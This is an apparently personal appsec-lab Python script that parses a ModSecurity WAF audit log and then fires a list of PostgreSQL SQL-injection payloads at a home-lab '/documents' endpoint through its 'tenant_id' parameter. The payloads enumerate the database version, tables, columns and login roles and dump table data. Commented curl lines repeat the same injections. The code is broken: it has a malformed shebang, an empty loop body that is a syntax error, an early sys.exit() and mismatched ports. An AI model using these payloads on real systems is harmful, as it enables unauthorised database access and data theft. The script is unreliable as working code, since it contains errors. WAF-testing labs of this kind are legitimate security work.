#!/usr/bin env python3
import os
import requests
import json
from pprint import pprint
import sys

"""Notes:
    - Use Raw Strings for Regex
    - Use f strings for building output to console
    - If you touch byte strings - convert to regular strings as soon as possible with .decode()
    - Convert json strings into python objects with json.loads()
    - Convert python objects into json strings json.dumps()
"""
logs = {}

with open("/home/mmossman/appsec-lab/websec/waf/logs/audit.log", "r", encoding='utf-8') as log_file:
    for line in log_file:
        data = json.loads(line)
        logs = {
            data['transaction']['request']['uri'] : {
                'status_code': data['transaction']['response']['http_code'],
                'producer': data['transaction']['producer']['modsecurity']
            }
        }
        for entry in data['transaction']['messages']:
            
        print(data['transaction']['request']['uri'])
        print(data['transaction']['response']['http_code'])
        print(data['transaction']['producer']['modsecurity'])
        for entry in data['transaction']['messages']:
            print(entry['message'])
            print(entry['details']['ruleId'])
            print(entry['details']['file'])
            print(entry['details']['lineNumber'])
        #print(json.dumps(data, indent=2))
        break

sys.exit()

print(os.ctermid())
payloads = [
        # Core Versioning
        "select version()", # List database version string
        "select current_setting('server_version')", 

        # Database info
        "select datname from pg_database",
        "select current_database(), pg_size_pretty(pg_database_size(current_database()))",
        "select datname from pg_database where not datistemplate", # Get all database on server

        # Table enumeration
        "select tablename from pg_tables where schemaname='public'", # Dump all tables listed as public
        "select table_schema, table_name from information_schema.tables",

        # Data Dump dummy_table
        "select * from dummy_table", # List all columns in dummy_table
        "select count(*) from dummy_table", # List count of rows in dummy_table
       
        # Data Dump documents
        "select * from documents",
        "select column_name, data_type from information_schema.columns where table_name='documents'", # List all column names with their data type from documents

        # Dump users and connection info
        "select rolname from pg_roles where rolcanlogin=true", # List users that can login
        "select rolname from pg_roles where rolcanlogin=true", # List PostgreSQL Users
        "select count(*) as connections from pg_stat_activity", # Active DB connections
        "select setting as current_setting from pg_settings where name = 'max_connections'", # List max allowed connections

        # System stats
        "select count(*) from pg_stat_activity",
        "select extname, extversion from pg_extension",

        # Function calls
        "select concat(owner, ' ', title) as owner_title FROM documents;"
        ]

result_ctr = 0
results_success = {}
results_fail = {}

for i in range(1):
    for payload in payloads:
        query_dict = {'tenant_id': payload }
        r = requests.get("http://compute.home.lab:8000/documents", params=query_dict)
        if r.status_code == 200:
            results_success[result_ctr] = [ r.status_code, payload ]
            print (r.status_code)
        elif r.status_code != 200:
            results_fail[result_ctr] = [r.status_code, payload ]
            print (r.status_code)
        result_ctr += 1

pprint(results_success, sort_dicts=False)

print("Requests Sent: {}".format(result_ctr))
print("Requests that returned 200: {}".format(len(results_success)))
print("Requests that return not 200: {}".format(len(results_fail)))

print("Send individual requests with curl http://compute.home.lab:5000/documents?tenant_id=;SELECT%20version();")

#for i in range(1):
#    for payload in payloads:
#        print("Request {}".format(payload))
#        inject = "curl -G --data-urlencode \"tenant_id={}\" http://compute.home.lab:5000/documents".format(payload)
#        os.system(inject)
#        time.sleep(.5)


# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20version();"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20COUNT(*)%20FROM%20dummy_table;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20name,%20age%20FROM%20dummy_table;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20tablename%20FROM%20pg_tables%20WHERE%20schemaname='public';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20column_name,%20data_type%20FROM%20information_schema.columns%20WHERE%20table_name='documents';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20datname,%20pg_database_size(datname)%20FROM%20pg_database;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20rolname%20FROM%20pg_roles%20WHERE%20rolcanlogin=true;"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20count(*)%20as%20active_connections%20FROM%20pg_stat_activity%20WHERE%20datname='docs';"
# curl "http://compute.home.lab:5000/documents?tenant_id=;SELECT%20datname,%20pg_size_pretty(pg_database_size(datname))%20as%20size%20FROM%20pg_database;"
